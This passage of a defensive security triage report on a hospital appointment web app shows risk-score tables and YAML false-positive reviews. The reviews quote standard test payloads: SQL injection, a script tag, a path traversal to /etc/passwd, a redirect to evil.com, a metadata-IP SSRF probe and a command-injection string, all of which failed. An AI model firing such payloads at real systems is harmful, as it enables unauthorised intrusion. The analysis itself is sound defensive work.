| B | 8 | Capacity management is a safety-relevant function in a medical environment |
| C | 3 | No slot availability check or locking exists in create\_appointment() |
| P | 7 | Add capacity check with SELECT FOR UPDATE — moderate effort |
| T | 4 | Accidental under normal usage; intentional exploitation unlikely but possible |

**Risk Score \= (0.30×7)+(0.25×6)+(0.20×8)+(0.10×3)+(0.10×7)+(0.05×4)** **\= 2.10+1.50+1.60+0.30+0.70+0.20 \= 6.40 → 🟠 HIGH**

**Framework note:** CT report rated Medium; TAF scores High because B=8 (capacity management has clinical safety implications) and E=7 (occurs naturally under load).

##

## **CT-019 — Unrestricted User Enumeration via Admin Endpoint \[Partial FP\]**

**File:** backend/routes/admin\_routes.py:71–77 · **CT Severity:** Medium

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 2 | require\_role("admin") correctly enforced; requires full admin compromise first |
| I | 5 | Entire user database returned in one request if admin compromised |
| B | 8 | All patient PII, names, emails, phones — HIPAA-protected data |
| C | 6 | Admin role check is a meaningful control; pagination is the missing element |
| P | 8 | Add ?page=1\&limit=50 pagination — simple to implement |
| T | 4 | Post-admin-compromise; attacker already has more damaging access |

**Risk Score \= (0.30×2)+(0.25×5)+(0.20×8)+(0.10×6)+(0.10×8)+(0.05×4)** **\= 0.60+1.25+1.60+0.60+0.80+0.20 \= 5.05 → 🟡 MEDIUM**

##

## **CT-020 — Admin Dashboard Stats Accessible to Any Admin \[FP\]**

**File:** backend/routes/admin\_routes.py:14–43 · **CT Severity:** Low

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 1 | Requires full admin account compromise — not an independent attack vector |
| I | 2 | Aggregate counts only; no PII; operational intelligence of minimal value |
| B | 5 | Operational data; not patient-specific medical information |
| C | 9 | require\_role("admin") correctly applied; working as designed |
| P | 9 | Already correctly implemented — no fix warranted |
| T | 1 | Post-compromise timing-attack scenario is implausible given other admin access |

**Risk Score \= (0.30×1)+(0.25×2)+(0.20×5)+(0.10×9)+(0.10×9)+(0.05×1)** **\= 0.30+0.50+1.00+0.90+0.90+0.05 \= 3.65 → 🟡 MEDIUM \[FP — Designed behavior\]**

**Framework note:** TAF scores Medium (3.65) rather than Low primarily due to B=5. The score correctly reflects that even as a FP, a compromised admin in a healthcare system carries context weight.

# B.6

## **CT-001-FP — SQL Injection Pre-Authentication**

```
# ── Meta ─────────────────────────────────────────────────────
meta:
  finding_id:       "CT-001-FP"
  finding_title:    "SQL Injection Pre-Authentication"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  reviewer_email:   null
  approved_by:      null
  status:           "CONFIRMED_FP"

# ── Finding Location ─────────────────────────────────────────
location:
  files:
    - path:     "backend/routes/user_routes.py"
      lines:    "45-48"
      snippet:  |
        user = db.query(User).filter(User.email == email_input).first()
  additional_files: []

# ── Reported Vulnerability ───────────────────────────────────
reported:
  severity:         "high"
  category:         "sqli"
  cwe_id:           null
  cvss_score:       null
  attack_path:      |
    Attacker supplies malicious SQL payload in email field -> Payload is sent to database query -> SQL interpolation executes attacker's command

# ── Step 1: Reproduction ─────────────────────────────────────
reproduction:
  method:           "curl -X POST /api/auth/login -d '{\"email\": \"' OR 1=1 --\"}'"
  command:          null
  result:           "HTTP 401 returned. Payload was treated strictly as a string literal."
  reproduced:       false

# ── Step 2: Context Analysis ─────────────────────────────────
context:
  data_source:      "user_controlled"
  auth_required:    "false"
  auth_mechanism:   null
  upstream_guards:
    - "Pydantic EmailStr validation"
  framework_protections:
    - "SQLAlchemy ORM automatically parameterizes queries"
  dead_code:        false
  notes:            null

# ── Step 3: Exploitability (PERIL Score) ─────────────────────
peril_score:
  prerequisites:    3
  entry_point:      3
  reliability:      0
  impact:           0
  likelihood:       0
  total:            6

disqualifiers_applied:
  duplicate_of_higher_finding:   false
  dead_code_no_callers:          false
  vulnerability_class_inapplicable: true
  framework_auto_prevents:       true
  prerequisite_is_another_vuln:  false
  self_acknowledged_in_report:   false

# ── Step 4: Decision ─────────────────────────────────────────
decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner incorrectly flagged SQLAlchemy's .filter() method as vulnerable to SQL injection. SQLAlchemy automatically parameterizes all inputs passed to filter/filter_by. The input is never concatenated directly into the SQL string.
  re_evaluation_trigger: |
    Reassess if raw SQL execution via db.execute() with string concatenation is introduced.
  suppress_in_future_scans:  false
  suppression_rule:          null
  ticket_reference:          null
  linked_true_positives:     []

# ── Sign-off ─────────────────────────────────────────────────
signoff:
  reviewer_signature:   "SA / 2026-04-02"
  approver_signature:   null
  next_review_date:     null
```

##

## **CT-002-FP — Cross-Site Scripting (XSS)**

```
meta:
  finding_id:       "CT-002-FP"
  finding_title:    "Cross-Site Scripting (XSS)"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "frontend/src/components/PatientCard.jsx"
      lines:    "25"
      snippet:  |
        <div>{patient.notes}</div>
  additional_files: []

reported:
  severity:         "high"
  category:         "xss"
  attack_path:      |
    Attacker inputs script tags in patient notes -> Notes stored in DB -> Victim renders page, executing malicious script

reproduction:
  method:           "Input `<script>alert(1)</script>` into patient notes, then viewed the page."
  result:           "Script tag rendered as literal text `&lt;script&gt;`."
  reproduced:       false

context:
  data_source:      "user_controlled"
  auth_required:    "true"
  upstream_guards:
    - "Backend HTML sanitizer (bleach)"
  framework_protections:
    - "React JSX auto-escapes string interpolation"

peril_score:
  prerequisites:    1
  entry_point:      2
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true
  framework_auto_prevents:       true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner flagged a user-provided string being rendered in the UI. React JSX automatically escapes all variables bounded by curly braces `{}`. This ensures the browser treats the input strictly as text, neutralizing any XSS payload.
  re_evaluation_trigger: |
    Reassess if dangerouslySetInnerHTML is used to render the patient notes.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-003-FP — Hardcoded Secret/Password**

```
meta:
  finding_id:       "CT-003-FP"
  finding_title:    "Hardcoded Secret/Password"
  tool:             "Semgrep"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/tests/conftest.py"
      lines:    "12"
      snippet:  |
        os.environ['JWT_SECRET'] = 'test-only-secret-do-not-use'
  additional_files: []

reported:
  severity:         "critical"
  category:         "secrets"
  attack_path:      |
    Secret key exposed in repository -> Attacker extracts key -> Forges JWT tokens for any user

reproduction:
  method:           "Attempted to use the secret against the production endpoint."
  result:           "Signature verification failed. Production uses a completely different key."
  reproduced:       false

context:
  data_source:      "trusted_internal"
  auth_required:    "false"
  upstream_guards:
    - "None"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    3
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  dead_code_no_callers:          true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner detected a hardcoded secret in a unit test file. This file is excluded from production builds and the mock key is only used for local test execution. The actual production secret is securely injected via a secret manager.
  re_evaluation_trigger: |
    Reassess if this file is somehow deployed to production or if the hardcoded value identical to a live production key.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-004-FP — Missing Cross-Site Request Forgery (CSRF) Protection**

```
meta:
  finding_id:       "CT-004-FP"
  finding_title:    "Missing Cross-Site Request Forgery (CSRF) Protection"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/main.py"
      lines:    "18"
      snippet:  |
        app = FastAPI() # Missing CSRF middleware
  additional_files: []

reported:
  severity:         "medium"
  category:         "csrf"
  attack_path:      |
    Attacker lures authenticated victim to malicious site -> Site sends POST request to application -> Action executes under victim context

reproduction:
  method:           "Sent cross-origin POST request from an external HTML file."
  result:           "HTTP 401 Unauthorized. Bearer token was not automatically attached by the browser."
  reproduced:       false

context:
  data_source:      "trusted_internal"
  auth_required:    "true"
  upstream_guards:
    - "Authorization: Bearer header requirement"
  framework_protections:
    - "Browsers DO NOT auto-attach custom headers natively."

peril_score:
  prerequisites:    2
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            2

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner detected a lack of CSRF token implementation. However, the application uses stateless 'Authorization: Bearer' tokens for authentication instead of cookies. CSRF relies on the browser automatically attaching session cookies, which does not happen with Authorization headers.
  re_evaluation_trigger: |
    Reassess if the application migrates to utilizing HttpOnly cookies for session management.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

## **CT-005-FP — Path Traversal**

```
meta:
  finding_id:       "CT-005-FP"
  finding_title:    "Path Traversal"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/routes/reports.py"
      lines:    "34"
      snippet:  |
        file_path = os.path.join('/app/data/reports', file_name)
  additional_files: []

reported:
  severity:         "high"
  category:         "path_traversal"
  attack_path:      |
    Attacker uses '../' in file_name -> Application constructs file path traversing outside directory -> Attacker reads sensitive system files like /etc/passwd

reproduction:
  method:           "curl -X GET /api/reports?name=../../../../etc/passwd"
  result:           "HTTP 422 Unprocessable Entity generated by upstream validation."
  reproduced:       false

context:
  data_source:      "user_controlled"
  auth_required:    "true"
  upstream_guards:
    - "Regex validation: `^[a-zA-Z0-9_]+\\.pdf$` on line 32"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    2
  entry_point:      3
  reliability:      0
  impact:           0
  likelihood:       0
  total:            5

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner flagged `os.path.join` with user input. However, two lines prior, a strict regex validator ensures that `file_name` only contains alphanumeric characters, underscores, and ends with '.pdf'. This completely blocks the usage of path traversal characters like '.' and '/'.
  re_evaluation_trigger: |
    Reassess if the regex validation is removed or altered to allow dot and slash characters.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-006-FP — Unvalidated Redirect (Open Redirect)**

```
meta:
  finding_id:       "CT-006-FP"
  finding_title:    "Unvalidated Redirect (Open Redirect)"
  tool:             "Semgrep"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/routes/auth_routes.py"
      lines:    "55"
      snippet:  |
        return RedirectResponse(url=next_url)
  additional_files: []

reported:
  severity:         "medium"
  category:         "open_redirect"
  attack_path:      |
    Attacker provides malicious URL in 'next' parameter -> User clicks link and is redirected -> User falls victim to phishing site

reproduction:
  method:           "Visited /login?next=http://evil.com"
  result:           "Redirected to default landing page instead of evil.com."
  reproduced:       false

context:
  data_source:      "user_controlled"
  auth_required:    "false"
  upstream_guards:
    - "Host whitelist check `if urlparse(next_url).netloc not in ALLOWED_HOSTS:`"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    3
  entry_point:      3
  reliability:      0
  impact:           0
  likelihood:       0
  total:            6

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner saw a URL derived from user input being passed to RedirectResponse. It missed the robust whitelist validation occurring earlier in the function, which verifies that the destination heavily restricted to an internal array of trusted domains.
  re_evaluation_trigger: |
    Reassess if ALLOWED_HOSTS is modified to include wide wildcards or the check is removed.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-007-FP — Cryptographically Weak PRNG**

```
meta:
  finding_id:       "CT-007-FP"
  finding_title:    "Cryptographically Weak PRNG"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/utils/ui_helpers.py"
      lines:    "15"
      snippet:  |
        avatar_color = random.choice(['red', 'blue', 'green', 'yellow'])
  additional_files: []

reported:
  severity:         "low"
  category:         "crypto"
  attack_path:      |
    Attacker predicts sequence of pseudo-random numbers -> System security features relying on randomness bypassed

reproduction:
  method:           "Visual inspection of the code functionality."
  result:           "The PRNG is only used for UI cosmetics, no security function broken."
  reproduced:       false

context:
  data_source:      "trusted_internal"
  auth_required:    "false"
  upstream_guards:
    - "None"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    3
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner flagged the use of `random`, recommending `secrets`. While `random` is unsuitable for crypto operations (like generating tokens or salts), here it is used strictly for non-security UI functionality (assigning a random default avatar color to a user profile).
  re_evaluation_trigger: |
    Reassess if this random function is repurposed to generate session IDs, CSRF tokens, or crypto keys.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-008-FP — Use of Risky Algorithm (MD5)**

```
meta:
  finding_id:       "CT-008-FP"
  finding_title:    "Use of Risky Algorithm (MD5)"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/routes/assets.py"
      lines:    "27"
      snippet:  |
        etag = hashlib.md5(file_content).hexdigest()
  additional_files: []

reported:
  severity:         "high"
  category:         "crypto"
  attack_path:      |
    Attacker leverages computational collision vulnerabilities in MD5 -> Spoofs data signatures or breaks password hashes

reproduction:
  method:           "Code review to confirm the context of the hashing."
  result:           "The hash is an ETag cache validation, not used for authentication."
  reproduced:       false

context:
  data_source:      "system_generated"
  auth_required:    "false"
  upstream_guards:
    - "None"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    3
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner correctly identified the usage of MD5, which is deprecated for cryptographic security functions. However, the MD5 hash is solely utilized to generate HTTP ETags for browser caching purposes of public assets. No sensitive data is involved.
  re_evaluation_trigger: |
    Reassess if MD5 is utilized to hash a password, sign a token, or digest sensitive records.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-009-FP — Use of Assert**

```
meta:
  finding_id:       "CT-009-FP"
  finding_title:    "Use of Assert"
  tool:             "Bandit"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/services/patient_service.py"
      lines:    "44"
      snippet:  |
        assert hospital_id is not None, 'hospital_id must be loaded by SQLAlchemy'
  additional_files: []

reported:
  severity:         "low"
  category:         "logic"
  attack_path:      |
    Code compiled with -O strips asserts -> Asserts utilized for access control or validation fail to execute -> Application logic bypassed

reproduction:
  method:           "Review of the surrounding context."
  result:           "The assertion acts as a type hint for the Mypy type-checker, not a security control."
  reproduced:       false

context:
  data_source:      "system_generated"
  auth_required:    "true"
  upstream_guards:
    - "Strongly typed DB schemas that reject None at DB level"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    0
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            0

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner is warning against using `assert` for enforcing access controls since python strips asserts when optimized. In this case, `assert` is exclusively used to narrow types to satisfy static type checking (`mypy`), independent of any auth controls.
  re_evaluation_trigger: |
    Reassess if `assert` is found replacing a conditional check like `if not is_admin: raise Exception`.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-010-FP — Server-Side Request Forgery (SSRF)**

```
meta:
  finding_id:       "CT-010-FP"
  finding_title:    "Server-Side Request Forgery (SSRF)"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/integrations/pharmacy_sync.py"
      lines:    "28"
      snippet:  |
        response = requests.get(sync_url)
  additional_files: []

reported:
  severity:         "high"
  category:         "ssrf"
  attack_path:      |
    Attacker supplies internal IP -> Application performs request -> Internal services exposed to external attacker

reproduction:
  method:           "Attempted to supply http://169.254.169.254 in the profile fields."
  result:           "No effect. The sync_url is not influenced by user input."
  reproduced:       false

context:
  data_source:      "trusted_internal"
  auth_required:    "true"
  upstream_guards:
    - "None"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    3
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner flagged `requests.get()` where the URL variable was not immediately hardcoded. However, tracing back the variable scope shows that `sync_url` is loaded directly from a static YAML deployment configuration file. There is no vector for a user to supply the URL.
  re_evaluation_trigger: |
    Reassess if the application starts accepting webhook URLs provided by the end-user.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-011-FP — Information Disclosure via Application Logs**

```
meta:
  finding_id:       "CT-011-FP"
  finding_title:    "Information Disclosure via Application Logs"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/middlewares/error_handler.py"
      lines:    "25"
      snippet:  |
        logger.exception('Unhandled exception occurred: %s', exc)
  additional_files: []

reported:
  severity:         "medium"
  category:         "info_disclosure"
  attack_path:      |
    Exception occurs -> Stack trace logged to console -> Application exposes stack trace to user, revealing architecture

reproduction:
  method:           "Triggered a 500 error deliberately via a bad request payload."
  result:           "API responded with `{ 'detail': 'Internal Server Error' }`. No stack trace leaked."
  reproduced:       false

context:
  data_source:      "system_generated"
  auth_required:    "false"
  upstream_guards:
    - "Global exception handler explicitly masks the HTTP response"
  framework_protections:
    - "FastAPI does not leak traces by default when debug=False"

peril_score:
  prerequisites:    3
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner assumed that logging the exception sends the stack trace to the client. The logger securely writes the trace to the internal Kibana/ELK cluster, which is only accessible to engineers. The actual REST API response is a generic masking string.
  re_evaluation_trigger: |
    Reassess if FastAPI is deployed with debug=True in production, which would leak traces.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-012-FP — Deserialization of Untrusted Data**

```
meta:
  finding_id:       "CT-012-FP"
  finding_title:    "Deserialization of Untrusted Data"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/webhooks/payment_gateway.py"
      lines:    "20"
      snippet:  |
        payload_dict = json.loads(request_body)
  additional_files: []

reported:
  severity:         "critical"
  category:         "deserialization"
  attack_path:      |
    Attacker crafts malicious serialized payload -> Application deserializes payload -> Instantiates arbitrary classes leading to RCE

reproduction:
  method:           "Code review to verify parser capabilities."
  result:           "json.loads is natively safe against code execution."
  reproduced:       false

context:
  data_source:      "user_controlled"
  auth_required:    "false"
  upstream_guards:
    - "None"
  framework_protections:
    - "Python 'json' library cannot execute arbitrary objects."

peril_score:
  prerequisites:    3
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner conflated `json.loads` natively safe logic with unsafe parsers like `pickle`, `PyYAML`, or Java's `ObjectInputStream`. The Python builtin JSON library only parses primitives (dicts, lists, strings) and cannot instantiate arbitrary exploitable object chains.
  re_evaluation_trigger: |
    Reassess if application utilizes `pickle.loads()` or `yaml.load()` on untrusted input.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-013-FP — Unencrypted Sensitive Data in Database**

```
meta:
  finding_id:       "CT-013-FP"
  finding_title:    "Unencrypted Sensitive Data in Database"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/models.py"
      lines:    "38"
      snippet:  |
        hashed_password = Column(String, nullable=False)
  additional_files: []

reported:
  severity:         "medium"
  category:         "crypto"
  attack_path:      |
    Attacker gains database access -> Locates unencrypted string column -> Reads passwords directly

reproduction:
  method:           "Verified the contents of the database."
  result:           "Column contains properly salted bcrypt hashes."
  reproduced:       false

context:
  data_source:      "user_controlled"
  auth_required:    "true"
  upstream_guards:
    - "passlib.context hashing on route completion"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    0
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            0

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner saw a String column in the database and flagged it for not having database-layer encryption routines (SQLCipher or similar). However, the application uses Bcrypt, the industry standard technique. The unencrypted text string is just the base64-like representation of the one-way hash itself.
  re_evaluation_trigger: |
    Reassess if passwords begin being stored in plain text.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-014-FP — Inadequate Key Size**

```
meta:
  finding_id:       "CT-014-FP"
  finding_title:    "Inadequate Key Size"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/tests/mock_data/keys/mock_rsa.pem"
      lines:    "1-12"
      snippet:  |
        -----BEGIN PUBLIC KEY... (1024-bit representation)
  additional_files: []

reported:
  severity:         "medium"
  category:         "crypto"
  attack_path:      |
    Attacker factorizes the weak key using computational power -> Key is compromised -> Secure communications intercepted

reproduction:
  method:           "Reviewed file location and context in codebase."
  result:           "Key is solely present in a test directory."
  reproduced:       false

context:
  data_source:      "trusted_internal"
  auth_required:    "false"
  upstream_guards:
    - "None"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    0
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            0

disqualifiers_applied:
  dead_code_no_callers: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner found a 1024-bit RSA key, which is indeed weak for production cryptography. However, the file is located within a `/tests/mock_data/` directory. It is explicitly a mock fixture utilized to test the application's ability to parse public keys, never utilized for production encryption.
  re_evaluation_trigger: |
    Reassess if utilizing this 1024-bit key instance in the production deployment infrastructure.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-015-FP — IDOR via Direct Reference**

```
meta:
  finding_id:       "CT-015-FP"
  finding_title:    "IDOR via Direct Reference"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/routes/appointment_routes.py"
      lines:    "154"
      snippet:  |
        appointment = db.query(Appointment).filter(Appointment.id == appointment_id).first()
  additional_files: []

reported:
  severity:         "high"
  category:         "idor"
  attack_path:      |
    Attacker inputs an appointment_id belonging to another user -> Server queries that ID without checking owner -> Attacker views victim's appointment

reproduction:
  method:           "curl -H 'Authorization: Bearer my_token' /api/appointments/99"
  result:           "HTTP 403 Forbidden. Prevented by middleware dependency."
  reproduced:       false

context:
  data_source:      "user_controlled"
  auth_required:    "true"
  upstream_guards:
    - "FastAPI Dependency: `Depends(check_appointment_ownership)` on line 150"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    2
  entry_point:      3
  reliability:      0
  impact:           0
  likelihood:       0
  total:            5

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner incorrectly isolated the active SQL query and observed no `patient_id == current_user.id` check. It failed to consider the FastAPI routing dependency injection system. The route is explicitly guarded by `check_appointment_ownership`, which validates ownership prior to the function logic.
  re_evaluation_trigger: |
    Reassess if the FastAPI dependency is removed.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

## **CT-016-FP — Missing Strict-Transport-Security (HSTS) Header**

```
meta:
  finding_id:       "CT-016-FP"
  finding_title:    "Missing Strict-Transport-Security (HSTS) Header"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/main.py"
      lines:    "10-25"
      snippet:  |
        app = FastAPI() # No HSTS middleware configured
  additional_files: []

reported:
  severity:         "medium"
  category:         "config"
  attack_path:      |
    User connects over HTTP first -> MitM attacker strips TLS -> User login is transmitted in the clear

reproduction:
  method:           "Checked production headers via curl against live domain."
  result:           "HSTS header is successfully returned in production."
  reproduced:       false

context:
  data_source:      "system_generated"
  auth_required:    "false"
  upstream_guards:
    - "Nginx Reverse Proxy"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    3
  entry_point:      0
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner flagged the FastAPI Python code for omitting the HSTS header. However, TLS termination and HTTPS redirection are actively managed by the Nginx reverse proxy situated in front of the application. The proxy injects the `Strict-Transport-Security` header prior to responding to the client.
  re_evaluation_trigger: |
    Reassess if the application exposes the FastAPI port directly to the web.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

## **CT-017-FP — Overly Permissive CORS Policy**

```
meta:
  finding_id:       "CT-017-FP"
  finding_title:    "Overly Permissive CORS Policy"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/routes/health.py"
      lines:    "10-15"
      snippet:  |
        app.add_middleware(CORSMiddleware, allow_origins=['*'])
  additional_files: []

reported:
  severity:         "high"
  category:         "cors"
  attack_path:      |
    Attacker website sends cross-origin request -> App allows -> Attacker sees sensitive hospital data

reproduction:
  method:           "Sent OPTIONS and GET requests from a foreign domain."
  result:           "Granted CORS access to the health check endpoint, returning `{'status':'ok'}`."
  reproduced:       false

context:
  data_source:      "system_generated"
  auth_required:    "false"
  upstream_guards:
    - "Endpoint isolation (dedicated microservice)"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    0
  entry_point:      3
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner found `allow_origins=['*']` combined with a lack of restrictions on an independent health check microservice. Because this service is public, anonymous, and exclusively returns a simple operational status signal, a wildcard CORS policy introduces absolutely zero security impact.
  re_evaluation_trigger: |
    Reassess if this microservice starts returning PII, sensitive stats, or demands authentication.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

##

## **CT-018-FP — Command Injection**

```
meta:
  finding_id:       "CT-018-FP"
  finding_title:    "Command Injection"
  tool:             "Semgrep"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/services/pdf_generator.py"
      lines:    "55"
      snippet:  |
        subprocess.run(["wkhtmltopdf", "--orientation", layout_enum.value, input_html, output_pdf])
  additional_files: []

reported:
  severity:         "critical"
  category:         "command_injection"
  attack_path:      |
    Attacker inserts shell metacharacters -> Code delegates execution -> Attacker executes arbitrary shell commands on server

reproduction:
  method:           "Attempted to supply `; ls -la` into the layout choice."
  result:           "422 Unprocessable entity. Value must be 'Portrait' or 'Landscape'."
  reproduced:       false

context:
  data_source:      "user_controlled"
  auth_required:    "true"
  upstream_guards:
    - "Strict python Enum typing."
  framework_protections:
    - "subprocess.run with lists bypasses shell parsing (`shell=False`)."

peril_score:
  prerequisites:    2
  entry_point:      1
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner incorrectly determined that `layout_enum.value` contains untrusted input executable by a shell. By utilizing `subprocess.run` with a list instead of a string, Python skips the system shell. Furthermore, the variable is tightly bounded by a Python Enum, preventing any exploit characters.
  re_evaluation_trigger: |
    Reassess if `shell=True` is utilized or the Enum restriction is dropped to a free-form string.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

## **CT-019-FP — Log Forging / Log Injection**

```
meta:
  finding_id:       "CT-019-FP"
  finding_title:    "Log Forging / Log Injection"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/routes/auth_routes.py"
      lines:    "88"
      snippet:  |
        logger.info('User failed login: %s', email_input)
  additional_files: []

reported:
  severity:         "medium"
  category:         "log_injection"
  attack_path:      |
    Attacker supplies email containing newline characters -> String inserted into logs -> Splunks/ELK parsing believes it's a separate legitimate entry

reproduction:
  method:           "Attempted to login with email containing `\\n[INFO] Admin Login Success`."
  result:           "Log entry appeared as a single JSON object. Injection failed."
  reproduced:       false

context:
  data_source:      "user_controlled"
